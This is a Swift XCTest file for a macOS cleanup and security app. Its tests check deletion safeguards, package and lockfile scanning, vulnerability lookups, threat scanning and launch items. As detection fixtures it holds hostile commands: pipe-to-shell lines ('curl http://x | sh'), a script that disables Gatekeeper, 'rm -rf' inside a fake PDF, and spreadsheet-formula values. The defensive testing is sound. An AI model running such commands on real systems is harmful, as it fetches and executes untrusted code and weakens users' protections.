import XCTest

final class CoreTests: XCTestCase {
    private var root = ""
    private var home: String { root + "/home" }
    private var guardian: DeletionGuard { DeletionGuard(home: home, temporary: root + "/tmp", applications: root + "/Applications") }

    override func setUpWithError() throws {
        // realpath : /var est un lien vers /private/var.
        let base = URL(fileURLWithPath: NSTemporaryDirectory()).resolvingSymlinksInPath().path
        root = String(cString: realpath(base, nil)!) + "/macpanel-tests-" + UUID().uuidString
        for folder in ["home", "tmp", "Applications"] { try make(folder) }
    }

    override func tearDownWithError() throws { try FileManager.default.removeItem(atPath: root) }

    private func make(_ folder: String) throws {
        try FileManager.default.createDirectory(atPath: root + "/" + folder, withIntermediateDirectories: true)
    }

    @discardableResult
    private func write(_ path: String, _ content: String = "x", bytes: Int? = nil) throws -> String {
        let full = root + "/" + path
        try FileManager.default.createDirectory(atPath: full.parentPath, withIntermediateDirectories: true)
        try (bytes.map { Data(repeating: 7, count: $0) } ?? Data(content.utf8)).write(to: URL(fileURLWithPath: full))
        return full
    }

    private func exists(_ path: String) -> Bool { FileManager.default.fileExists(atPath: path) }

    // MARK: Garde-fous de suppression

    func testGuardRefusesEssentialPaths() throws {
        for path in ["home/Library/Keychains/login.keychain-db", "home/.ssh/id_ed25519", "home/Library/Mail/a", "home/p/.git/HEAD", "home/Documents/a", "home/.zshrc"] { try write(path) }
        for path in ["", "/Library", "/Library/Caches", "/Library/Keychains/login.keychain-db", "/.ssh", "/.ssh/id_ed25519", "/Library/Mail/a",
                     "/Documents", "/documents", "/p/.git", "/p/.git/HEAD", "/.zshrc", "/Documents/..", "/Documents/../.ssh"] {
            XCTAssertNotNil(guardian.refusal(for: home + path), "devrait être refusé : \(path)")
        }
        for path in ["/", "/System", "/usr/bin/git", "/etc/hosts", "relatif/a", root] { XCTAssertNotNil(guardian.refusal(for: path), path) }
    }

    func testGuardAllowsOrdinaryFilesButOnlyRegenerablePermanently() throws {
        let document = try write("home/Documents/photo.jpg")
        let cache = try write("home/Library/Caches/com.exemple/data")
        try write("home/app/package.json")
        let module = try write("home/app/node_modules/a/index.js")
        XCTAssertNil(guardian.refusal(for: document))
        XCTAssertNotNil(guardian.refusal(for: document, permanently: true))
        XCTAssertNil(guardian.refusal(for: cache.parentPath, permanently: true))
        XCTAssertNil(guardian.refusal(for: module.parentPath.parentPath, permanently: true))
        XCTAssertNotNil(guardian.refusal(for: home + "/app", permanently: true))
    }

    func testGuardFollowsParentLinksToTheirRealLocation() throws {
        let secret = try write("ailleurs/secret")
        try make("home/Library/Caches")
        try FileManager.default.createSymbolicLink(atPath: home + "/Library/Caches/lien", withDestinationPath: secret.parentPath)
        XCTAssertNotNil(guardian.refusal(for: home + "/Library/Caches/lien/secret", permanently: true))
    }

    func testDeletingLinkKeepsItsTarget() async throws {
        let target = try write("home/Documents/important")
        try make("home/Library/Caches")
        let link = home + "/Library/Caches/lien"
        try FileManager.default.createSymbolicLink(atPath: link, withDestinationPath: target.parentPath)
        let report = await Deleter.delete([DeletionItem(path: link, size: 0)], permanently: true, guardian: guardian)
        XCTAssertEqual(report.removed, [link])
        XCTAssertTrue(exists(target))
    }

    func testRefusedDeletionLeavesFileInPlace() async throws {
        let key = try write("home/.ssh/id")
        let report = await Deleter.delete([DeletionItem(path: key, size: 1)], permanently: true, guardian: guardian)
        XCTAssertEqual(report.failures.count, 1)
        XCTAssertEqual(report.bytes, 0)
        XCTAssertTrue(exists(key))
    }

    // MARK: Mesure

    func testMeasureCountsHardLinksOnceAndIgnoresLinkTargets() throws {
        let file = try write("home/a/gros", bytes: 1_000_000)
        try FileManager.default.linkItem(atPath: file, toPath: home + "/a/lien-physique")
        try write("home/b/autre", bytes: 5_000_000)
        try FileManager.default.createSymbolicLink(atPath: home + "/a/vers-b", withDestinationPath: home + "/b")
        let size = DiskWalker.measure(home + "/a").bytes
        XCTAssertGreaterThanOrEqual(size, 1_000_000)
        XCTAssertLessThan(size, 1_200_000)
    }

    // MARK: Nettoyage

    func testCleanupSkipsSystemCachesAndFlagsRunningApps() async throws {
        for name in ["com.apple.Safari", "com.exemple.ouverte", "com.exemple.fermee"] { try write("home/Library/Caches/\(name)/d", bytes: 2_000_000) }
        var scanner = CleanupScanner(home: home, temporary: root + "/tmp", applications: root + "/Applications", skipped: [])
        scanner.runningApps = ["com.exemple.ouverte"]
        let items = await scanner.scan(.appCaches).items
        XCTAssertEqual(Set(items.map(\.title)), ["com.exemple.ouverte", "com.exemple.fermee"])
        XCTAssertEqual(items.first { $0.title == "com.exemple.ouverte" }?.risk, .review)
        XCTAssertEqual(items.first { $0.title == "com.exemple.fermee" }?.risk, .safe)
    }

    func testRecentTemporaryFilesAreKept() async throws {
        let old = try write("tmp/vieux", bytes: 2_000_000)
        try write("tmp/recent", bytes: 2_000_000)
        try FileManager.default.setAttributes([.modificationDate: Date().addingTimeInterval(-10 * 86_400)], ofItemAtPath: old)
        let scanner = CleanupScanner(home: home, temporary: root + "/tmp", applications: root + "/Applications", skipped: [])
        let titles = await scanner.scan(.temporary).items.map(\.title)
        XCTAssertEqual(titles, ["vieux"])
    }

    func testDockerIsReviewedAndNeverTouchesVolumes() async throws {
        let log = root + "/docker.log"
        let stub = try write("docker", """
        #!/bin/sh
        if [ "$1" = system ]; then
          echo '{"Type":"Images","Reclaimable":"1.837GB (24%)"}'
          echo '{"Type":"Containers","Reclaimable":"5.973kB (0%)"}'
          echo '{"Type":"Local Volumes","Reclaimable":"900MB (90%)"}'
          echo '{"Type":"Build Cache","Reclaimable":"5.791GB"}'
        else echo "$@" >> '\(log)'; fi
        """)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: stub)
        var scanner = CleanupScanner(home: home, temporary: root + "/tmp", applications: root + "/Applications", skipped: [])
        scanner.docker = Docker(executable: stub)
        let items = await scanner.scan(.docker).items
        XCTAssertEqual(items.map(\.size), [5_791_000_000, 1_837_000_000])
        XCTAssertTrue(items.allSatisfy { $0.risk == .review })
        let report = await Deleter.delete(items.map(\.target), permanently: false, guardian: guardian, docker: scanner.docker)
        XCTAssertTrue(report.failures.isEmpty)
        XCTAssertEqual(try String(contentsOfFile: log, encoding: .utf8), "builder prune --all --force\nimage prune --all --force\n")

        scanner.docker = Docker(executable: "/usr/bin/false")
        let stopped = await scanner.scan(.docker).items
        XCTAssertTrue(stopped.isEmpty)
    }

    func testShellTimeoutStopsHangingProgram() async {
        let start = Date()
        let output = await Shell.run("/bin/sleep", ["20"], timeout: 0.5)
        XCTAssertNotEqual(output.status, 0)
        XCTAssertLessThan(Date().timeIntervalSince(start), 5)
    }

    func testDiskAlertFiresOnceUntilSpaceRecovers() {
        var alert = DiskAlert()
        XCTAssertFalse(alert.shouldNotify(available: 200, threshold: 100))
        XCTAssertTrue(alert.shouldNotify(available: 90, threshold: 100))
        XCTAssertFalse(alert.shouldNotify(available: 80, threshold: 100))
        XCTAssertFalse(alert.shouldNotify(available: 105, threshold: 100))
        XCTAssertFalse(alert.shouldNotify(available: 95, threshold: 100))
        XCTAssertFalse(alert.shouldNotify(available: 150, threshold: 100))
        XCTAssertTrue(alert.shouldNotify(available: 95, threshold: 100))
    }

    // MARK: Projets

    func testProjectScanRespectsGit() async throws {
        try write("home/dev/app/package.json", "{}")
        try write("home/dev/app/.gitignore", "node_modules\ndist\nout\n")
        try write("home/dev/app/node_modules/a/i.js", bytes: 500_000)
        try write("home/dev/app/dist/b.js", bytes: 400_000)
        try write("home/dev/app/build/versionne.js", bytes: 300_000)
        try write("home/dev/app/out/video.mp4", bytes: 200_000)
        try write("home/dev/app/packages/ui/package.json", "{}")
        try write("home/dev/app/packages/ui/node_modules/c/i.js", bytes: 500_000)
        let app = home + "/dev/app"
        for arguments in [["init", "-q"], ["add", ".gitignore", "package.json", "build"]] {
            let output = await Shell.run("/usr/bin/git", ["-C", app] + arguments)
            XCTAssertEqual(output.status, 0, output.text)
        }
        let projects = await ProjectScanner.scan(home + "/dev")
        XCTAssertEqual(projects.map(\.name), ["app"])
        let found = Dictionary(uniqueKeysWithValues: projects[0].artifacts.map { ($0.relativePath, $0.isSafe) })
        XCTAssertEqual(found, ["node_modules": true, "packages/ui/node_modules": true, "dist": true, "out": false])
    }

    // MARK: Paquets

    func testLockfileParsers() {
        func check(_ file: String, _ text: String, _ expected: [String], line: UInt = #line) {
            XCTAssertEqual(Set(LockfileParser.parse(name: file, text: text).map { "\($0.name)@\($0.version)" }), Set(expected), file, line: line)
        }
        check("package-lock.json", """
        {"packages":{"":{"version":"1.0.0"},"node_modules/a":{"version":"1.2.3","resolved":"https://registry.npmjs.org/a/-/a.tgz"},
        "node_modules/a/node_modules/@s/b":{"version":"2.0.0"},"node_modules/local":{"link":true,"resolved":"packages/local"},
        "node_modules/prive":{"version":"1.0.0","resolved":"https://npm.entreprise.fr/prive.tgz"},"node_modules/alias":{"name":"vrai","version":"3.0.0"}}}
        """, ["a@1.2.3", "@s/b@2.0.0", "vrai@3.0.0"])
        check("package-lock.json", #"{"dependencies":{"a":{"version":"1.0.0","dependencies":{"b":{"version":"2.0.0"}}}}}"#, ["a@1.0.0", "b@2.0.0"])
        check("pnpm-lock.yaml", "importers:\n  .:\n    dependencies:\npackages:\n\n  '@s/a@1.0.0':\n    resolution: {integrity: x}\n  b@2.0.0(react@18.0.0):\n    x: y\n  /c/3.0.0_react@18:\n    x: y\n  /@s/d@4.0.0:\n    x: y\n  e@file:../e:\n    x: y\n",
              ["@s/a@1.0.0", "b@2.0.0", "c@3.0.0", "@s/d@4.0.0"])
        check("yarn.lock", "# yarn lockfile v1\n\n\n\"@s/a@^1.0.0\", \"@s/a@^1.1.0\":\n  version \"1.2.0\"\n  resolved \"https://registry.yarnpkg.com/x\"\n\nb@^2:\n  version \"2.1.0\"\n", ["@s/a@1.2.0", "b@2.1.0"])
        check("yarn.lock", "__metadata:\n  version: 8\n\n\"a@npm:^1.0.0\":\n  version: 1.0.5\n  resolution: \"a@npm:1.0.5\"\n", ["a@1.0.5"])
        check("bun.lock", "{\n \"packages\": {\n    \"a\": [\"a@1.0.0\", \"\", {}, \"sha\"],\n    \"@s/b\": [\"@s/b@2.0.0\", \"\"],\n    \"w\": [\"w@workspace:packages/w\"],\n } }", ["a@1.0.0", "@s/b@2.0.0"])
        check("Cargo.lock", "[[package]]\nname = \"serde\"\nversion = \"1.0.1\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n\n[[package]]\nname = \"moi\"\nversion = \"0.1.0\"\n", ["serde@1.0.1"])
        check("uv.lock", "[[package]]\nname = \"flask\"\nversion = \"3.0.0\"\nsource = { registry = \"https://pypi.org/simple\" }\n\n[[package]]\nname = \"moi\"\nversion = \"0.1\"\nsource = { virtual = \".\" }\n", ["flask@3.0.0"])
        check("requirements.txt", "Flask==2.0.1 # web\nrequests[socks]==2.31.0\nlibre>=1\n", ["flask@2.0.1", "requests@2.31.0"])
        check("Gemfile.lock", "GEM\n  specs:\n    rails (7.0.1)\n      rack (>= 2)\n\nPLATFORMS\n", ["rails@7.0.1"])
    }

    func testInstalledPackagesAndInstallScripts() throws {
        try write("home/p/node_modules/a/package.json", #"{"name":"a","version":"1.0.0","scripts":{"postinstall":"curl http://x.y/z | sh"}}"#)
        try write("home/p/node_modules/a/dist/package.json", #"{"name":"interne","version":"9.9.9"}"#)
        try write("home/p/node_modules/@s/b/package.json", #"{"name":"@s/b","version":"2.0.0","scripts":{"postinstall":"node-gyp rebuild"}}"#)
        try write("home/venv/lib/typing_extensions-4.1.0.dist-info/METADATA")
        let inventory = PackageScanner.scan(home)
        XCTAssertEqual(Set(inventory.locations.keys.map { "\($0.name)@\($0.version)" }), ["a@1.0.0", "@s/b@2.0.0", "typing-extensions@4.1.0"])
        XCTAssertEqual(inventory.suspicious.map(\.name), ["a 1.0.0"])
        XCTAssertNotNil(PackageScanner.suspiciousScript(["postinstall": "node bundle.js"]))
        XCTAssertNil(PackageScanner.suspiciousScript(["postinstall": "node install.js", "test": "curl x | sh"]))
    }

    func testOSVClassifiesMalwareFollowsPagesAndReportsErrors() async throws {
        var inventory = PackageInventory()
        for name in ["chalk", "lodash", "sain", "@prive/x"] { inventory.add(PackageRef(ecosystem: .npm, name: name, version: "4.0.0"), at: "/p/" + name) }
        let client = OSVClient(fetch: { request in
            let ok = HTTPURLResponse(url: request.url!, statusCode: 200, httpVersion: nil, headerFields: nil)!
            guard request.url!.path.hasSuffix("querybatch") else {
                return (Data(#"{"summary":"Injection","database_specific":{"severity":"HIGH"},"affected":[{"package":{"name":"lodash","ecosystem":"npm"},"ranges":[{"type":"SEMVER","events":[{"introduced":"0"},{"fixed":"4.17.21"},{"fixed":"3.9.0"}]}]}]}"#.utf8), ok)
            }
            let body = try JSONSerialization.jsonObject(with: request.httpBody!) as! [String: [[String: Any]]]
            let results = body["queries"]!.map { query -> [String: Any] in
                let name = (query["package"] as! [String: String])["name"]!
                XCTAssertFalse(name.hasPrefix("@prive"))
                switch (name, query["page_token"] as? String) {
                case ("chalk", nil): return ["next_page_token": "suite"]
                case ("chalk", _): return ["vulns": [["id": "MAL-1"]]]
                case ("lodash", _): return ["vulns": [["id": "GHSA-1"]]]
                default: return [:]
                }
            }
            return (try JSONSerialization.data(withJSONObject: ["results": results]), ok)
        })
        let findings = try await client.check(inventory, excluding: ["@prive/"])
        XCTAssertEqual(findings.map(\.ref.name), ["chalk", "lodash"])
        XCTAssertEqual(findings.map(\.risk), [.malicious, .high])
        XCTAssertEqual(findings[1].advisories[0].fixedIn, "4.17.21")

        let broken = OSVClient(fetch: { (Data(), HTTPURLResponse(url: $0.url!, statusCode: 400, httpVersion: nil, headerFields: nil)!) })
        do { _ = try await broken.check(inventory); XCTFail("une erreur réseau ne doit pas passer pour « aucun problème »") } catch {}
    }

    func testFlawExport() {
        let ref = PackageRef(ecosystem: .npm, name: "@s/b", version: "1.0.0")
        let finding = PackageFinding(ref: ref, advisories: [
            Advisory(id: "GHSA-1", summary: "Texte ; avec \"guillemets\"\net retour", risk: .high, fixedIn: "1.0.1"),
            Advisory(id: "GHSA-2", summary: "=HYPERLINK(\"http://x\")", risk: .unknown, fixedIn: nil),
        ], locations: [NSHomeDirectory() + "/p/b", "/a"])
        let csv = FlawReport.csv([finding], suspicious: [SuspiciousPackage(name: "@SUM(1)", path: "/z", reason: "Script")], separator: ";")
        let rows = csv.components(separatedBy: "\r\n")
        XCTAssertTrue(csv.hasPrefix("\u{FEFF}\"Gravité\";"))
        XCTAssertEqual(rows.count, 5)
        XCTAssertEqual(rows[1], "\"Élevée\";\"npm\";\"@s/b\";\"1.0.0\";\"1.0.1\";\"GHSA-1\";\"Texte ; avec \"\"guillemets\"\"\net retour\";\"https://osv.dev/vulnerability/GHSA-1\";\"/a | ~/p/b\"")
        XCTAssertTrue(rows[2].contains(";\"'=HYPERLINK("))
        XCTAssertTrue(rows[3].contains(";\"'@SUM(1)\";"))
    }

    /// Chaque texte a sa version anglaise et française, avec les mêmes variables.
    func testTranslationsAreComplete() throws {
        let resources = URL(filePath: #filePath).deletingLastPathComponent().deletingLastPathComponent().appending(path: "Resources")
        for name in ["Localizable", "InfoPlist"] {
            let json = try JSONSerialization.jsonObject(with: Data(contentsOf: resources.appending(path: name + ".xcstrings"))) as? [String: Any]
            let strings = try XCTUnwrap(json?["strings"] as? [String: [String: Any]])
            XCTAssertFalse(strings.isEmpty)
            func variables(_ text: String) -> [String] { text.matches(of: /%(?:lld|d|@)/).map { String($0.0) }.sorted() }
            for (key, entry) in strings {
                let languages = entry["localizations"] as? [String: [String: Any]] ?? [:]
                for language in ["en", "fr"] {
                    let plural = (languages[language]?["variations"] as? [String: [String: [String: Any]]])?["plural"]
                    let forms = plural.map { Array($0.values) } ?? [languages[language] ?? [:]]
                    if let plural { XCTAssertEqual(Set(plural.keys), ["one", "other"], key) }
                    for form in forms {
                        let value = (form["stringUnit"] as? [String: String])?["value"] ?? ""
                        XCTAssertFalse(value.isEmpty, "« \(key) » n'est pas traduit (\(language))")
                        if name == "Localizable" { XCTAssertEqual(variables(value), variables(key), "variables de « \(key) » (\(language))") }
                    }
                }
            }
        }
    }

    func testUpdates() async throws {
        XCTAssertTrue(UpdateClient.isNewer("1.10", than: "1.9"))
        XCTAssertTrue(UpdateClient.isNewer("1.0.1", than: "1.0"))
        XCTAssertFalse(UpdateClient.isNewer("1.0.0", than: "1.0"))
        XCTAssertFalse(UpdateClient.isNewer("1.9", than: "2.0"))
        func client(_ status: Int, tag: String = "v1.2", link: String = "https://github.com/devDavidjs/MacPanel/releases/download/v1.2/MacPanel-1.2.dmg") -> UpdateClient {
            let json = #"{"tag_name":"\#(tag)","assets":[{"name":"SHA256.txt","browser_download_url":"https://x"},{"name":"MacPanel-1.2.dmg","browser_download_url":"\#(link)"}]}"#
            return UpdateClient(fetch: { (Data(json.utf8), HTTPURLResponse(url: $0.url!, statusCode: status, httpVersion: nil, headerFields: nil)!) })
        }
        let release = try await client(200).latest()
        XCTAssertEqual(release?.version, "1.2")
        XCTAssertEqual(release?.download.lastPathComponent, "MacPanel-1.2.dmg")
        let none = try await client(404).latest()
        XCTAssertNil(none)
        for broken in [client(500), client(200, tag: "beta"), client(200, link: "https://exemple.fr/MacPanel-1.2.dmg")] {
            do { _ = try await broken.latest(); XCTFail("une réponse douteuse ne doit pas proposer de téléchargement") } catch {}
        }
    }

    // MARK: Menaces

    func testDisguisedFiles() throws {
        let machO: [UInt8] = [0xCF, 0xFA, 0xED, 0xFE, 0, 0, 0, 0]
        XCTAssertEqual(ThreatScanner.disguise(name: "facture.pdf", header: machO)?.level, .danger)
        XCTAssertEqual(ThreatScanner.disguise(name: "facture.pdf.app", header: [])?.level, .danger)
        XCTAssertNil(ThreatScanner.disguise(name: "facture.pdf", header: Array("%PDF-1.7".utf8)))
        XCTAssertNil(ThreatScanner.disguise(name: "programme", header: machO))
    }

    func testSuspiciousScripts() throws {
        let script = try write("home/Downloads/helper.command", "#!/bin/bash\nsudo spctl --master-disable\n")
        XCTAssertEqual(ThreatScanner.inspect(script, isExecutable: true, size: 50, inArrivalZone: true)?.level, .danger)
        XCTAssertNil(ThreatScanner.inspect(script, isExecutable: true, size: 50, inArrivalZone: false))
        XCTAssertNil(ThreatScanner.suspiciousCommand(in: "npm install && npm run build"))
        XCTAssertNil(ThreatScanner.suspiciousCommand(in: "curl -O https://exemple.fr/a.zip"))
    }

    func testFullFileScan() async throws {
        try write("home/Downloads/helper.command", "#!/bin/bash\nsudo spctl --master-disable\n")
        try write("home/Documents/facture.pdf", "#!/bin/sh\nrm -rf x\n")
        try write("home/Documents/vraie.pdf", "%PDF-1.7 contenu")
        try make("home/Documents/photo.jpg.app")
        try write("home/p/node_modules/a/x.pdf", "#!/bin/sh\n")
        var names: [String] = [], files = 0
        for await event in ThreatScanner.scanFiles(FileManager.default.children(of: home), zones: [home + "/Downloads"]) {
            switch event { case .finding(let found): names.append(found.path.lastPathComponent); case .progress(let count, _): files += count }
        }
        XCTAssertEqual(Set(names), ["helper.command", "facture.pdf", "photo.jpg.app"])
        XCTAssertEqual(files, 3)
    }

    func testClamAV() async throws {
        XCTAssertEqual(ClamAV.parse("/a/b: c.exe: Win.Test.EICAR_HDB-1 FOUND")?.path, "/a/b: c.exe")
        XCTAssertNil(ClamAV.parse("/a/b: OK"))
        try write("home/Downloads/a", "a"); try write("home/Downloads/b", "b"); try write("home/Downloads/vide", "")
        func run(_ body: String) async throws -> (infected: Int, scanned: Int?, unreadable: Int, failed: Bool) {
            let stub = try write("clamscan-\(UUID().uuidString)", "#!/bin/sh\nlist=${2#--file-list=}\n" + body)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: stub)
            var result = (infected: 0, scanned: Int?.none, unreadable: 0, failed: false)
            for await event in ClamAV.scan([home], executable: stub, updatesDatabase: false) {
                switch event {
                case .infected: result.infected += 1
                case .failed: result.failed = true
                case .finished(let scanned, let unreadable): (result.scanned, result.unreadable) = (scanned, unreadable)
                case .updating, .progress: break
                }
            }
            return result
        }
        let infected = try await run("grep -v b$ \"$list\" | sed 's/$/: Eicar FOUND/'; echo; grep b$ \"$list\" | sed 's/$/: OK/'; exit 1")
        XCTAssertEqual(infected.infected, 1); XCTAssertEqual(infected.scanned, 2); XCTAssertFalse(infected.failed)
        let partial = try await run("grep b$ \"$list\" | sed 's/$/: OK/'; exit 2")
        XCTAssertEqual(partial.scanned, 1); XCTAssertEqual(partial.unreadable, 1); XCTAssertFalse(partial.failed)
        let broken = try await run("echo 'ERROR: no database'; exit 2")
        XCTAssertTrue(broken.failed); XCTAssertNil(broken.scanned)
    }

    func testLaunchItems() throws {
        let plist = try write("home/Library/LaunchAgents/a.plist", """
        <?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>fr.exemple.a</string>
        <key>ProgramArguments</key><array><string>/introuvable/programme</string></array><key>RunAtLoad</key><true/></dict></plist>
        """)
        let item = try XCTUnwrap(LaunchItems.parse(plist, scope: .user, disabled: ["fr.exemple.a"]))
        XCTAssertFalse(item.isEnabled)
        XCTAssertEqual(item.issueLevel, .warning)
        XCTAssertEqual(LaunchItems.diagnose(program: "/bin/sh", arguments: ["/bin/sh", "-c", "curl http://x | sh"]).1, .danger)
        XCTAssertNil(LaunchItems.diagnose(program: "/bin/ls", arguments: ["/bin/ls"]).0)
        XCTAssertEqual(LaunchItems.parseDisabled("\t\"a.b\" => disabled\n\t\"c.d\" => enabled\n"), ["a.b"])
    }

    func testCodeSignature() throws {
        XCTAssertEqual(CodeSignature.check("/bin/ls").status, .trusted)
        XCTAssertEqual(CodeSignature.check(try write("home/script", "#!/bin/sh\n")).status, .unsigned)
    }

    // MARK: Fichiers et apps

    func testDuplicatesCompareWholeContent() async throws {
        let base = String(repeating: "a", count: 100_000)
        let original = try write("home/a.bin", base + "1")
        try write("home/copie.bin", base + "1")
        try write("home/different.bin", base + "2")
        try FileManager.default.linkItem(atPath: original, toPath: home + "/lien-physique.bin")
        try FileManager.default.setAttributes([.modificationDate: Date(timeIntervalSince1970: 1000)], ofItemAtPath: original)
        let groups = await FileFinder.duplicates(in: home, over: 1000)
        XCTAssertEqual(groups.count, 1)
        XCTAssertEqual(groups.first?.files.count, 2)
        XCTAssertEqual(groups.first?.files.last?.path.lastPathComponent, "copie.bin")
    }

    func testLeftoversMatchExactIdentifier() throws {
        try write("home/Library/Caches/com.exemple.app/d")
        try write("home/Library/Caches/com.exemple.app.autre/d")
        try write("home/Library/Preferences/com.exemple.app.plist")
        XCTAssertEqual(Set(AppInventory.leftovers(bundleID: "com.exemple.app", home: home).map(\.path.lastPathComponent)), ["com.exemple.app", "com.exemple.app.plist"])
        XCTAssertTrue(AppInventory.leftovers(bundleID: "com.apple.finder", home: home).isEmpty)
    }
}
